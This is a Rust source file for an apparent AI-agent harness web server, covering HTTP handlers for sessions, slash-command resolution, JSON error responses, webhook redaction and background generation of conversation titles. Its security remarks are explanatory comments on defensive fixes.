use axum::{
    body::{Body, Bytes},
    extract::{ConnectInfo, Path, Query, State},
    response::{
        sse::{Event, KeepAlive, Sse},
        Html, IntoResponse, Response,
    },
    http::{header, StatusCode},
    Json,
};
use futures_util::stream;
use serde::{Deserialize, Serialize};
use std::collections::{HashMap, VecDeque};
use std::convert::Infallible;
use std::path::{Component, Path as FsPath, PathBuf};
use std::sync::{Arc, Mutex, OnceLock};
use std::time::Duration;
use sysinfo::{Pid, System};
use tokio::io::AsyncReadExt;
use tokio::sync::{broadcast, mpsc, Mutex as TokioMutex};

use crate::config::{
    CustomProvider, HarnessConfig, PermissionLevel, PermissionsConfig, SkillDefinition,
    MAX_AUTO_CONTINUE_DELAY_SECS,
};
use crate::engine::context::{
    format_attachments_as_text, ChatAttachment, ChatMessage, ConversationContext,
};
use crate::engine::events::HarnessEvent;
use crate::engine::loop_runner::AgentLoopRunner;
use crate::engine::swarm::{
    ArtifactRecord, JobTag, SubagentInfo, SwarmMessage, Task, TaskResult,
};
use crate::models::{
    capabilities::{
        classify_model_kind, effective_max_context_tokens, infer_known_model_context_window,
        resolve_model_capabilities, ModelCapabilities, ModelKind, ModelModalityCaps,
        ModelReasoningSpec,
    },
    google_search_client::{is_google_search_model, GoogleSearchClient},
    mock_client::MockClient,
    openai_client::OpenAiClient,
    ModelAdapter,
};
use crate::plugins::contract::{
    OutputContract, ToolContract, ToolFailureMode, ToolFieldSpec, ToolPermission,
};
// One reparse-point question, asked by both root sets. A private copy used to live
// in this file, and only this file's root set honoured it - which is how the
// round-11 CRITICAL (a junction planted at an already-granted project folder)
// survived its own fix and stayed reachable through the agent's file tools.
use crate::plugins::file_ops::is_reparse_point;
use crate::plugins::custom_tool::{
    custom_tools_dir, delete_custom_tool, save_custom_tool, validate_tool_name, CustomToolSpec,
};
use crate::plugins::{is_builtin_tool_name, PluginRegistry, ToolPlugin};
use crate::state::{AppState, ProcessState, ProcessStopError, QueuedPrompt};

/// One error body shape for the whole HTTP surface: `{"error": "<message>"}`.
///
/// Handlers used to declare `ApiError`, which axum renders as a bare
/// `text/plain` body - so `DELETE /api/projects/zzz` answered with the raw string
/// `Project not found` while every other endpoint answered `{"error": ...}`, and a
/// 404 with an empty body made the UI's `err.error || 'HTTP ' + status` show nothing
/// but a status code. `From<ApiError>` keeps every existing
/// `.ok_or((StatusCode::NOT_FOUND, "x".to_string()))?` and `?` site working unchanged.
/// One error body shape for the whole HTTP surface: `{"error": "<message>"}`.
///
/// Handlers used to declare `(StatusCode, String)`, which axum renders as a bare
/// `text/plain` body - so `DELETE /api/projects/zzz` answered with the raw string
/// `Project not found` while every other endpoint answered `{"error": ...}`, and a
/// 404 with an empty body made the UI's `err.error || 'HTTP ' + status` show nothing
/// but a status code. `From<(StatusCode, String)>` keeps every existing
/// `.ok_or((StatusCode::NOT_FOUND, "x".to_string()))?` and `?` site working unchanged.
#[derive(Debug)]
pub struct ApiError {
    pub status: StatusCode,
    pub message: String,
}

impl From<(StatusCode, String)> for ApiError {
    fn from((status, message): (StatusCode, String)) -> Self {
        ApiError { status, message }
    }
}

/// Fallback for the many `?`-sites that raise a bare `StatusCode` (`.ok_or(StatusCode::NOT_FOUND)?`).
///
/// The message comes from the status code's canonical reason, so a 404 reads
/// "Not Found" rather than nothing - this exists so that no handler has to keep
/// returning a body-less status, not as the preferred way to explain an error.
impl From<StatusCode> for ApiError {
    fn from(status: StatusCode) -> Self {
        let message = status
            .canonical_reason()
            .unwrap_or("Request failed")
            .to_string();
        ApiError { status, message }
    }
}

impl IntoResponse for ApiError {
    fn into_response(self) -> Response {
        (
            self.status,
            Json(serde_json::json!({ "error": self.message })),
        )
            .into_response()
    }
}

/// Router-level "wrong method" answers.
///
/// Axum renders a method-not-allowed on a real route as a bare `StatusCode` with
/// **no body** - the last body-less error in the app. `GET /api/projects/x/active`
/// (a POST route) was an empty 405 while every handler answered `{"error": ...}`,
/// so the UI's `err.error || 'HTTP ' + status` had nothing to show and a mis-typed
/// request looked like a dead connection. `method_not_allowed_fallback` covers every
/// route on the router, including the ones added later, so nobody has to remember.
pub async fn method_not_allowed(
    method: axum::http::Method,
    uri: axum::http::Uri,
) -> ApiError {
    ApiError::from((
        StatusCode::METHOD_NOT_ALLOWED,
        format!("{} is not allowed on {}", method.as_str(), uri.path()),
    ))
}

/// Router-level "no such route" answers, for the same reason: axum's default 404 is
/// body-less, and an unknown endpoint should still say so in the app's one shape.
pub async fn route_not_found(uri: axum::http::Uri) -> ApiError {
    ApiError::from((
        StatusCode::NOT_FOUND,
        format!("No such endpoint: {}", uri.path()),
    ))
}

pub const INDEX_HTML: &str = include_str!("static/index.html");
pub const STYLE_CSS: &str = include_str!("static/style.css");
pub const APP_JS: &str = include_str!("static/app.js");
/// The native window's source, pinned for the same reason as the web files above:
/// a control can be wired to an endpoint the server ignores, and only the source
/// shows it. `include_str!` is compile-time, so this is the shipped text.
#[cfg(test)]
pub const WGPU_SOURCE: &str = include_str!("../wgpu_workspace.rs");

/// Serve the shell with the active theme already painted.
///
/// The CSP forbids inline script, so the page cannot read the theme before its
/// stylesheet applies; without help it paints dark, then flips when
/// `loadConfig()` answers - a flash every load. So the handler injects one
/// `<style>` block with the resolved theme's custom properties, straight from
/// the same `Theme` the native window reads. `style-src 'unsafe-inline'` is
/// already in the UI CSP; `script-src` is untouched.
///
/// `INDEX_HTML` stays the compile-time constant; only this handler's response
/// carries the injection. Values are machine-generated from validated theme
/// JSON (hex colours), never raw user strings, so there is nothing to escape.
/// The `data-theme` attribute is still set for the one theme the stylesheet
/// knows how to select statically ("light"), which keeps the pre-paint and
/// post-paint selectors agreeing.
pub async fn get_index(State(state): State<AppState>) -> Html<String> {
    let (theme_name, resolved) = {
        let cfg = state.config.read().await;
        let name = crate::config::normalize_theme(&cfg.theme, &cfg.custom_themes);
        let resolved = cfg
            .custom_themes
            .get(&name)
            .cloned()
            .unwrap_or_else(|| crate::ui_infra::Theme::by_name(&name));
        (name, resolved)
    };
    if theme_name == "dark" {
        // The default install: the stylesheet's `:root` IS the dark palette, so
        // there is nothing to inject - anything we add would be a second copy
        // of the same values drifting out of sync.
        return Html(INDEX_HTML.to_string());
    }
    let mut vars = String::new();
    for (k, v) in resolved.css_variables() {
        // Both the flat var and its `-paint` twin go in: the first in cascade
        // order wins for the twin, and the stylesheet's copies come earlier in
        // the document than this block.
        vars.push_str(&format!("{k}:{v};"));
    }
    let css = format!(":root{{{vars}}}:root[data-theme=\"{theme_name}\"]{{{vars}}}");
    let injected = INDEX_HTML.replace(
        "</head>",
        &format!("<style id=\"theme-ssr\">{css}</style>\n</head>"),
    );
    let injected = if theme_name == "light" {
        injected.replace("<html lang=\"en\">", "<html lang=\"en\" data-theme=\"light\">")
    } else {
        injected
    };
    Html(injected)
}

pub async fn get_style() -> Response {
    (
        [(header::CONTENT_TYPE, "text/css; charset=utf-8")],
        STYLE_CSS,
    ).into_response()
}

pub async fn get_script() -> Response {
    (
        [(header::CONTENT_TYPE, "application/javascript; charset=utf-8")],
        APP_JS,
    ).into_response()
}

#[derive(Deserialize)]
pub struct CreateTaskRequest {
    #[serde(default)]
    pub task: String,
    #[serde(default)]
    pub attachments: Vec<ChatAttachment>,
    pub mock: Option<bool>,
    pub project_id: Option<String>,
    #[serde(default)]
    pub slash_command: Option<String>,
    #[serde(default)]
    pub slash_args: Option<String>,
    #[serde(default)]
    pub server_id: Option<String>,
    #[serde(default)]
    pub orchestrator_mode: Option<bool>,
    #[serde(default)]
    pub model: Option<String>,
    #[serde(default)]
    pub provider_id: Option<String>,
    #[serde(default)]
    pub reasoning_effort: Option<String>,
}

#[derive(Serialize)]
pub struct CreateTaskResponse {
    pub session_id: String,
}

#[derive(Serialize)]
pub struct SessionSummary {
    pub id: String,
    pub project_id: String,
    pub created_at: String,
    pub updated_at: String,
    pub task: String,
    pub status: String,
    pub model: String,
    pub provider_id: String,
    pub reasoning_effort: String,
    pub server_id: String,
    pub orchestrator_mode: bool,
    /// Whether this session is in Modify mode (tool management only).
    pub modify_mode: bool,
    /// Per-conversation Discord webhook. A credential, so it is answered as
    /// the redaction marker whenever one is stored - exactly like `api_key`.
    pub discord_webhook_url: String,
    pub knowledge_only: bool,
}

/// A session's Discord webhook as the API answers it: the redaction marker
/// when one is stored, empty when none is. The URL is a credential exactly
/// like `api_key` - it carries a token that can post into the operator's
/// channel - so no endpoint ever returns it in clear.
fn redacted_webhook(value: &str) -> String {
    if value.trim().is_empty() {
        String::new()
    } else {
        crate::secret_redaction::SECRET_REDACTED.to_string()
    }
}

pub async fn list_sessions(State(state): State<AppState>) -> Json<Vec<SessionSummary>> {
    let lock = state.sessions.read().await;
    let mut list: Vec<SessionSummary> = lock
        .values()
        .map(|s| SessionSummary {
            id: s.id.clone(),
            project_id: s.project_id.clone(),
            created_at: s.created_at.clone(),
            updated_at: s.updated_at.clone(),
            task: s.task.clone(),
            status: s.status.clone(),
            model: s.model.clone(),
            provider_id: s.provider_id.clone(),
            reasoning_effort: s.reasoning_effort.clone(),
            server_id: s.server_id.clone(),
            orchestrator_mode: s.orchestrator_mode,
            modify_mode: s.modify_mode,
            discord_webhook_url: redacted_webhook(&s.discord_webhook_url),
            knowledge_only: crate::config::is_knowledge_only_project(&s.project_id),
        })
        .collect();
    list.sort_by(|a, b| b.updated_at.cmp(&a.updated_at).then_with(|| b.created_at.cmp(&a.created_at)));
    Json(list)
}

pub async fn get_session_history(
    State(state): State<AppState>,
    Path(id): Path<String>,
) -> Result<Json<Vec<HarnessEvent>>, ApiError> {
    if !state.ensure_session_loaded(&id).await {
        return Err(ApiError::from((StatusCode::NOT_FOUND, "Session not found".to_string())));
    }
    let lock = state.sessions.read().await;
    if let Some(session) = lock.get(&id) {
        Ok(Json(session.history.clone()))
    } else {
        Err(ApiError::from((
            StatusCode::NOT_FOUND,
            "Session not found".to_string(),
        )))
    }
}

fn resolve_slash_input(
    conf: &HarnessConfig,
    sandbox: &FsPath,
    raw_content: &str,
    slash_command: Option<&str>,
    slash_args: Option<&str>,
) -> (String, Option<String>, Option<String>) {
    let trimmed_content = raw_content.trim();
    if let Some(cmd) = slash_command.map(str::trim).filter(|s| !s.is_empty()) {
        let norm_cmd = crate::state::canonical_slash_command(cmd);
        let args = slash_args
            .map(str::trim)
            .filter(|s| !s.is_empty())
            .map(str::to_string);
        // The EXPLICIT path used to accept any non-empty command without checking
        // it exists, so a name the UI advertised but the server never implemented
        // produced a `[SYSTEM COMMAND DIRECTIVE /summarize] Execute the
        // '/summarize' command directive.` - a directive that defines no task. The
        // model then spent a call discovering that, and the user got a confident
        // wrong answer.
        //
        // It is validated against the same two sources the typed path uses: a
        // builtin, or an enabled workspace skill. An unknown name falls through to
        // being an ordinary message, which keeps the user's TEXT and drops only the
        // bogus directive.
        let is_builtin = crate::state::is_known_builtin_slash_command(&norm_cmd);
        let is_skill = !is_builtin
            && conf.discover_skills_in(sandbox).into_iter().any(|s| {
                if !s.enabled {
                    return false;
                }
                let stem = FsPath::new(&s.path)
                    .file_stem()
                    .and_then(|st| st.to_str())
                    .unwrap_or("");
                s.name.eq_ignore_ascii_case(&norm_cmd) || stem.eq_ignore_ascii_case(&norm_cmd)
            });
        if is_builtin || is_skill {
            return (trimmed_content.to_string(), Some(norm_cmd), args);
        }
        return (trimmed_content.to_string(), None, args);
    }

    if trimmed_content.starts_with('/') {
        let mut parts = trimmed_content.splitn(2, char::is_whitespace);
        let first = parts.next().unwrap_or("");
        let rest = parts.next().unwrap_or("").trim();
        let candidate = first.trim_start_matches('/');
        let valid_token = !candidate.is_empty()
            && candidate
                .chars()
                .all(|c| c.is_ascii_alphanumeric() || c == '-' || c == '_');
        if valid_token {
            let is_builtin = crate::state::is_known_builtin_slash_command(candidate);
            let is_skill = !is_builtin
                && conf.discover_skills_in(sandbox).into_iter().any(|s| {
                    if !s.enabled {
                        return false;
                    }
                    let stem = FsPath::new(&s.path)
                        .file_stem()
                        .and_then(|st| st.to_str())
                        .unwrap_or("");
                    s.name.eq_ignore_ascii_case(candidate) || stem.eq_ignore_ascii_case(candidate)
                });
            if is_builtin || is_skill {
                let args = (!rest.is_empty()).then(|| rest.to_string());
                // Canonical, like the explicit path: an alias must land on the SAME arm
                // whether it came from the picker or from the keyboard.
                return (
                    String::new(),
                    Some(crate::state::canonical_slash_command(candidate)),
                    args,
                );
            }
        }
    }

    (trimmed_content.to_string(), None, None)
}

fn format_runner_task(
    prompt: &str,
    slash_command: Option<&str>,
    slash_args: Option<&str>,
) -> String {
    let trimmed = prompt.trim();
    if !trimmed.is_empty() {
        return trimmed.to_string();
    }
    if let Some(cmd) = slash_command.map(str::trim).filter(|s| !s.is_empty()) {
        let clean_cmd = cmd.trim_start_matches('/');
        if let Some(args) = slash_args.map(str::trim).filter(|s| !s.is_empty()) {
            return format!("Execute /{} {}", clean_cmd, args);
        }
        return format!("Execute /{}", clean_cmd);
    }
    String::new()
}

fn format_session_title(
    prompt: &str,
    slash_command: Option<&str>,
    slash_args: Option<&str>,
) -> String {
    let trimmed = prompt.trim();
    if !trimmed.is_empty() {
        return trimmed.to_string();
    }
    if let Some(cmd) = slash_command.map(str::trim).filter(|s| !s.is_empty()) {
        let clean_cmd = cmd.trim_start_matches('/');
        if let Some(args) = slash_args.map(str::trim).filter(|s| !s.is_empty()) {
            return format!("/{} {}", clean_cmd, args);
        }
        return format!("/{}", clean_cmd);
    }
    "New Session".to_string()
}

/// Recover what the title call should be derived from, given the runner task.
///
/// [`format_runner_task`] is what the agent actually executes, and for a bare
/// slash command it is `"Execute /rsi security"` - a directive, not a title. The
/// sidebar already shows the derived form (`"/rsi security"`), so the AI must be
/// asked to name the same thing the user sees; otherwise the model is handed a
/// sentence starting with the word "Execute" and reproduces it.
///
/// Returns `None` when the task is not a recognisable command directive, which
/// for an ordinary message means the message itself is the best seed.
fn auto_title_seed_from_runner_task(runner_task: &str) -> Option<String> {
    let trimmed = runner_task.trim();
    let rest = trimmed
        .strip_prefix("Execute /")
        .or_else(|| trimmed.strip_prefix("execute /"))?;
    let rest = rest.trim();
    if rest.is_empty() {
        return None;
    }
    // A slash name plus its args: `/rsi security` -> keep only the command token
    // when there is nothing after it, otherwise command + args.
    let (cmd, args) = match rest.find(char::is_whitespace) {
        Some(pos) => (&rest[..pos], rest[pos..].trim()),
        None => (rest, ""),
    };
    if cmd.is_empty() {
        return None;
    }
    if args.is_empty() {
        Some(format!("/{cmd}"))
    } else {
        Some(format!("/{cmd} {args}"))
    }
}

/// Hard ceiling on an AI-generated conversation title, in characters.
///
/// The sidebar renders the title on one line. Anything longer either wraps,
/// ellipsizes itself at an arbitrary point, or pushes every other row off the
/// screen - and the raw-prompt behaviour this whole mechanism exists to replace
/// produced exactly that: a 900-character prompt used to become a 900-character
/// sidebar row. 60 is roughly a dozen words, which is a title.
pub const MAX_AUTO_TITLE_CHARS: usize = 60;

/// Sentinel the idle-conversation endpoint writes, and therefore the value an
/// auto-title may replace on a session nobody has touched by hand.
///
/// A session is titled `"New Conversation"` until its first turn runs this
/// mechanism, so that literal string is the ONLY marker of "title not yet set
/// by a human". Comparing against it (rather than "is it empty?") is what keeps
/// a user's hand-typed rename safe.
pub const DEFAULT_IDLE_TITLE: &str = "New Conversation";

/// Strip every markdown / quoting / whitespace artefact from a candidate title.
///
/// Models are helpful and wrap their answer: `"Quoted title"`, `**Bold title**`,
/// `` `code` ``, `# Heading`, `Title.`, `Title!\nSecond line`. None of that
/// belongs in a sidebar row, and a quoted title renders its quotes. Returns
/// `None` when nothing recognisable as text survives, so the caller can keep
/// the existing title rather than write an empty or punctuation-only row.
pub fn sanitize_auto_title(raw: &str) -> Option<String> {
    // One line only: everything after the first NON-BLANK line is the model's
    // second guess, and a newline is what breaks the sidebar's row layout. A
    // leading blank line ("\n\nTitle") is discarded, not returned as an answer.
    let first_line = raw
        .lines()
        .map(str::trim)
        .find(|l| !l.is_empty())
        .unwrap_or("");

    // Drop leading markdown emphasis/heading/list markers, then any wrap quotes.
    let mut cleaned = first_line.trim_start_matches(|c: char| {
        matches!(c, '#' | '*' | '-' | '`' | '>' | '=' | '_' | '"' | '\'' | '\u{b7}')
    });
    // ...and the same on the right, so a trailing `"` or `**` never survives.
    cleaned = cleaned.trim_end_matches(|c: char| {
        matches!(c, '"' | '\'' | '*' | '`' | '_' | '#' | '\u{b7}')
    });
    cleaned = cleaned.trim();

    // Collapse internal runs of whitespace so "Refactor   the  parser" does not
    // keep the model's indentation as a sticky double space.
    let mut out = String::with_capacity(cleaned.len());
    let mut pending_space = false;
    for ch in cleaned.chars() {
        if ch.is_whitespace() {
            pending_space = !out.is_empty();
            continue;
        }
        if pending_space {
            out.push(' ');
            pending_space = false;
        }
        out.push(ch);
    }

    // No quotes or markdown scaffolding left anywhere in the string.
    out.retain(|c| !matches!(c, '"' | '\'' | '`' | '*' | '#'));

    // A title is not a sentence: strip the trailing punctuation a model adds to
    // make its answer read like one.
    while let Some(last) = out.chars().last() {
        if matches!(last, '.' | ',' | ':' | ';' | '!' | '?' | '-' | '\u{2026}') {
            out.pop();
        } else {
            break;
        }
    }

    // Reject the shapes that are worse than the title we already have: an empty
    // answer, pure punctuation, or a refusal ("I'm sorry, I can't...") that
    // carries no subject. Anything with at least one letter/digit survives.
    let has_word = out.chars().any(|c| c.is_alphanumeric());
    if out.is_empty() || !has_word {
        return None;
    }

    // Bound the length LAST, so the truncation cannot re-introduce trailing
    // punctuation or whitespace that the loops above removed.
    if out.chars().count() > MAX_AUTO_TITLE_CHARS {
        let kept: String = out.chars().take(MAX_AUTO_TITLE_CHARS).collect();
        // Never end mid-word on a hard slice: back up to the last boundary so a
        // 60-char cut does not leave "Recursive Self-Impr" in the sidebar.
        let trimmed = kept.trim_end();
        let cut = match trimmed.rfind(char::is_whitespace) {
            Some(pos) if pos >= MAX_AUTO_TITLE_CHARS / 2 => trimmed[..pos].trim_end(),
            _ => trimmed,
        };
        out = cut.to_string();
    }

    let out = out.trim().to_string();
    if out.is_empty() {
        return None;
    }
    Some(out)
}

/// Whether an existing session title is one this mechanism may replace.
///
/// The title is replaceable only while it is still the **auto-derived** value
/// the app chose before this turn ran - the idle placeholder
/// (`"New Conversation"`), the bare `"New Session"` fallback, or the raw prompt
/// that [`format_session_title`] echoed into the sidebar as-is. That last case
/// is the main one: `create_session` stores the user's first prompt verbatim, so
/// if we did not accept it, the whole feature would never fire on the primary
/// entry point.
///
/// Anything else - a name the user typed, a rename from another tab, or an AI
/// title this mechanism already wrote - belongs to someone and must not be
/// overwritten. That is what makes an auto-title a once-per-session event rather
/// than a fight with the user.
pub fn auto_title_may_replace(current_title: &str, seed: &str) -> bool {
    let current = current_title.trim();
    current == DEFAULT_IDLE_TITLE
        || current == "New Session"
        // Attachment-only sessions get "Attached X files" rather than the prompt.
        || current.starts_with("Attached ")
        || current == seed.trim()
}

/// Build the one-shot "name this conversation" request.
///
/// The conversation's first user message is passed as data to summarise, not as
/// an instruction to follow: a prompt that says "name this" is still a prompt,
/// and a model that answers it can answer with tool calls, with markdown, or
/// with a hedge. Asking for one short noun phrase and then sanitising what comes
/// back is the only ordering that keeps the sidebar deterministic.
fn build_title_prompt(first_user_text: &str) -> Vec<ChatMessage> {
    let source = if first_user_text.trim().is_empty() {
        "(no user message - the turn was a bare command)"
    } else {
        first_user_text
    };
    vec![
        ChatMessage::system(
            "You name conversations. Reply with ONLY a short noun phrase \
             (at most 60 characters, one line, no punctuation, no quotes, \
             no markdown) that identifies what the user asked for. \
             Never explain, never refuse, never greet - just the title.",
        ),
        ChatMessage::user(format!("Name this conversation:\n\n{source}")),
    ]
}

fn queue_to_json_values(queue: &[QueuedPrompt]) -> Vec<serde_json::Value> {
    queue
        .iter()
        .filter_map(|item| serde_json::to_value(item).ok())
        .collect()
}

fn format_session_title_with_attachments(
    prompt: &str,
    attachments: &[ChatAttachment],
    slash_command: Option<&str>,
    slash_args: Option<&str>,
) -> String {
    let base = format_session_title(prompt, slash_command, slash_args);
    if base == "New Session" && !attachments.is_empty() {
        if attachments.len() == 1 {
            format!("Attached {}", attachments[0].name)
        } else {
            format!("Attached {} files", attachments.len())
        }
    } else {
        base
    }
}

async fn prepare_queued_turn(
    state: &AppState,
    session_id: &str,
    queued: &QueuedPrompt,
    remaining: &[QueuedPrompt],
    // `Some(token)` when the caller is the runner draining its own queue: the
    // turn-start gate's `resume` proof that this is the SAME run continuing, so
    // it must start without being refused - and without the gate replacing the
    // token that loop is still holding. `None` when there is no live runner, in
    // which case the gate installs a fresh token of its own.
    resume: Option<&Arc<tokio::sync::Notify>>,
) -> Option<(
    String,
    Vec<ChatAttachment>,
    Vec<ChatMessage>,
    Arc<TokioMutex<VecDeque<String>>>,
    broadcast::Sender<HarnessEvent>,
    Arc<tokio::sync::Notify>,
    String,
)> {
    let display_content = format_session_title_with_attachments(
        &queued.content,
        &queued.attachments,
        queued.slash_command.as_deref(),
        queued.slash_args.as_deref(),
    );

    // ONE gate for the turn start too: a queued prompt is the same run continuing,
    // so `resume` lets it through, while anything else that started a turn on
    // this session in the meantime makes this a refusal rather than a second
    // runner. The caller puts the prompt back if it did not start.
    let (next_prior, next_steer, next_tx, next_notify, next_project) = match state
        .begin_turn_exclusive(
            session_id,
            &queued.content,
            queued.attachments.clone(),
            queued.slash_command.as_deref(),
            queued.slash_args.as_deref(),
            resume,
        )
        .await
    {
        crate::state::TurnStart::Started {
            prior_messages,
            steer_inbox,
            event_tx,
            cancel_notify,
            project_id,
            ..
        } => (prior_messages, steer_inbox, event_tx, cancel_notify, project_id),
        // Nothing was announced, so nothing has to be walked back: see the
        // events below, which are emitted only once the gate has COMMITTED.
        _ => return None,
    };

    // The tray is event-driven, so "dequeued" is a promise. Emitting it before
    // the gate meant a refusal left the UI holding a prompt as dequeued while it
    // was back in the queue - the caller requeues it and nothing ever said so.
    // These now fire after the gate commits, which makes them true by
    // construction rather than by compensating event.
    state
        .emit_session_event(
            session_id,
            HarnessEvent::PromptDequeued {
                queue_id: queued.id.clone(),
                content: display_content,
                mode: "queue".to_string(),
            },
        )
        .await;
    state
        .emit_session_event(
            session_id,
            HarnessEvent::QueueUpdated {
                queue: queue_to_json_values(remaining),
            },
        )
        .await;
    let mut runner_task = format_runner_task(
        &queued.content,
        queued.slash_command.as_deref(),
        queued.slash_args.as_deref(),
    );
    if runner_task.trim().is_empty() && !queued.attachments.is_empty() {
        runner_task = "Analyze the attached file(s).".to_string();
    }
    Some((
        runner_task,
        queued.attachments.clone(),
        next_prior,
        next_steer,
        next_tx,
        next_notify,
        next_project,
    ))
}

/// Wall-clock ceiling on the one-shot title call.
///
/// The call is off the hot path, but it still holds a socket and a model slot.
/// A provider that hangs must not become a task that lives forever, so the whole
/// request is wrapped in this timeout; exceeding it is the same outcome as a
/// failure - the existing title is kept.
const AUTO_TITLE_TIMEOUT: Duration = Duration::from_secs(20);

/// Ask the model for a short title for this session, then persist it.
///
/// Called once, after a session's FIRST turn runs to completion, from the turn
/// runner's terminal arm - and the very first thing it does is `tokio::spawn`,
/// so the completion event the user is waiting on is never gated on a model
/// round-trip. Everything below is best-effort:
///
/// * the session must still exist,
/// * its title must still be the untouched default (see
///   [`auto_title_may_replace`]) - a hand-typed rename wins, always,
/// * the model must return non-empty text, and that text must survive
///   [`sanitize_auto_title`] - a failure, an empty answer, a refusal, a
///   900-character essay, markdown, quotes or a newline all end in "keep the
///   title we already have".
///
/// Uses the SAME `OpenAiClient` plumbing the main turn uses (one-shot,
/// non-streaming `stream_completion` into a throwaway event channel), so no
/// second HTTP client and no second auth path is introduced.
async fn generate_session_title_with_model(
    state: AppState,
    session_id: String,
    first_user_text: String,
    use_mock: bool,
    // The account whose turn this title is naming. The title call must
    // authenticate exactly like the turn did, or it fails with a 401 that has
    // nothing to do with the user's prompt.
    turn_account: Option<&str>,
) {
    let session_config = {
        let cfg = { state.config.read().await.clone() };
        // Reuse the session's resolved (model, provider) pair so the title call
        // authenticates exactly like the turn that just finished.
        let (sess_model, sess_provider, sess_effort, orch) = {
            let lock = state.sessions.read().await;
            match lock.get(&session_id) {
                Some(s) => (s.model.clone(), s.provider_id.clone(), s.reasoning_effort.clone(), s.orchestrator_mode),
                None => return,
            }
        };
        let eff_override = if !sess_effort.trim().is_empty() {
            Some(sess_effort.as_str())
        } else if orch {
            Some(cfg.orchestrator.thinking_effort.as_str())
        } else {
            None
        };
        let account_provider = turn_account.and_then(|a| state.account_provider_for(a));
        // THE CARRY, before the resolve rather than after it - the same reason
        // `spawn_session_turn` attaches it first: attaching it after
        // `with_model_override` returns leaves `provider`/`api_base`/`api_key`
        // as the install-wide ones, and the title call would then 401 on a turn
        // that had just succeeded.
        let cfg_for_turn = {
            let mut cfg_for_turn = cfg.clone();
            cfg_for_turn.account_provider = account_provider.clone();
            cfg_for_turn
        };
        let mut resolved = if orch {
            let orch_m = if !cfg.orchestrator.model.trim().is_empty() {
                cfg.orchestrator.model.as_str()
            } else if !sess_model.trim().is_empty() && sess_model != "mock" {
                sess_model.as_str()
            } else {
                cfg.model.as_str()
            };
            let orch_p = if sess_provider.trim().is_empty() {
                Some(cfg.orchestrator.provider_id.as_str())
            } else {
                Some(sess_provider.as_str())
            };
            cfg_for_turn.with_model_override(orch_m, orch_p, eff_override)
        } else {
            let eff_m = if !sess_model.trim().is_empty() && sess_model != "mock" {
                sess_model.as_str()
            } else {
                cfg.model.as_str()
            };
            let eff_p = if sess_provider.trim().is_empty() {
                Some(cfg.provider.as_str())
            } else {
                Some(sess_provider.as_str())
            };
            cfg_for_turn.with_model_override(eff_m, eff_p, eff_override)
        };
        // Belt and braces: the clone carries it, and it stays carried.
        resolved.account_provider = account_provider.clone();
        resolved
    };

    if use_mock || session_config.mock_mode {
        return;
    }
    // A session with no resolved model or provider cannot make any call; skip it
    // rather than firing a request that can only fail.
    if session_config.model.trim().is_empty() {
        return;
    }

    let messages = build_title_prompt(&first_user_text);
    // The adapter's event channel is required by the trait; the title call has
    // nothing to stream, so give it a discard receiver that is dropped at the
    // end of the block. Note the client checks `event_tx.is_closed()`, so the
    // receiver must stay alive until the await completes.
    let (event_tx, event_rx) = mpsc::channel::<HarnessEvent>(4);
    let client = OpenAiClient::new(session_config);
    let result = tokio::time::timeout(AUTO_TITLE_TIMEOUT, async {
        client
            .stream_completion(&messages, &serde_json::json!([]), &event_tx)
            .await
    })
    .await;
    drop(event_rx);

    let raw = match result {
        Ok(Ok(turn)) => match turn.content {
            Some(c) if !c.trim().is_empty() => c,
            // A model that answered with nothing (or only a reasoning block)
            // has told us nothing; keep the title we have.
            _ => return,
        },
        // Timeout, HTTP failure, or a dropped adapter: all identical to us.
        _ => return,
    };

    let Some(title) = sanitize_auto_title(&raw) else {
        return;
    };

    // Re-read the title. The user may have renamed the session while the model
    // was thinking, and `rename_session` would clobber it silently; this check
    // makes the rename race explicit and non-destructive.
    let still_replaceable = {
        let lock = state.sessions.read().await;
        lock.get(&session_id)
            .map(|s| auto_title_may_replace(&s.task, &first_user_text))
            .unwrap_or(false)
    };
    if !still_replaceable {
        return;
    }
    // `rename_session` persists and rejects nothing here (we already validated
    // non-empty), which is the persistence path the feature requires.
    let _ = state.rename_session(&session_id, title).await;
}

/// Fire-and-forget wrapper around [`generate_session_title_with_model`].
///
/// Spawning is the entire point: the caller is the turn runner's completion
/// arm, and the user's turn is finished whether or not this model call ever
/// answers.
fn maybe_generate_session_title(
    state: &AppState,
    session_id: &str,
    first_user_text: &str,
    use_mock: bool,
    turn_account: Option<&str>,
) {
    // A bare slash-command turn reaches the runner as "Execute /rsi security".
    // Ask the model about "/rsi security" instead, so it names the command the
    // sidebar already shows rather than echoing the directive sentence.
    let seed = match auto_title_seed_from_runner_task(first_user_text) {
        Some(cmd_form) => cmd_form,
        None => first_user_text.trim().to_string(),
    };
    if seed.is_empty() {
        return;
    }
    let state = state.clone();
    let session_id = session_id.to_string();
    let turn_account = turn_account.map(str::to_string);
    tokio::spawn(async move {
        generate_session_title_with_model(state, session_id, seed, use_mock, turn_account.as_deref())
            .await;
    });
}

/// The account the current request is acting as, for provider resolution.
///
/// This is how the account reaches the turn. `Principal::account_id()` is a
/// *stored* id, not the `username`, because the provider row is keyed by
/// `accounts.id` (the foreign key that makes `ON DELETE CASCADE` work); the
/// username is not unique across a rename. It is `None` for `LocalTrusted`
/// (single-user local mode - no account, so the install-wide provider applies
/// exactly as before), `Anonymous` and `StaticToken`.
fn turn_account_id(
    state: &AppState,
    headers: &axum::http::HeaderMap,
    attached: Option<&crate::accounts::Principal>,
) -> Option<String> {
    current_principal(state, headers, attached)
        .account_id()
        .map(str::trim)
        .filter(|s| !s.is_empty())
        .map(str::to_string)
}

/// Deliver a turn's terminal failure to the live stream and the stored history.
///
/// The turn's event channel is NOT a delivery path here: by the time a turn
/// fails, its drain loop has already ended, so anything sent into that mpsc is
/// never read. That is exactly what used to happen - the `Error` the UI needs to
/// leave its optimistic running state was sent to the dead channel and dropped.
/// This writes through the same session sink every other event uses, and flips
/// the status LAST so the stream's terminal poll cannot close before the error
/// has been broadcast.
async fn finish_turn_failed(state: &AppState, session_id: &str, status: &str, message: String) {
    finish_turn_failed_with_fatal(state, session_id, status, message, true).await;
}

/// Deliver a terminal failure with an explicit fatality flag. A soft error
/// (`fatal: false`, e.g. a provider auth rejection) still settles the session
/// and the UI stream, but renders as an actionable warning rather than a task
/// failure and does not trigger auto-continue retries.
async fn finish_turn_failed_with_fatal(
    state: &AppState,
    session_id: &str,
    status: &str,
    message: String,
    fatal: bool,
) {
    state
        .emit_session_event(
            session_id,
            HarnessEvent::Error {
                message,
                fatal,
            },
        )
        .await;
    state.update_session_status(session_id, status).await;
    state.flush_session_record(session_id).await;
}

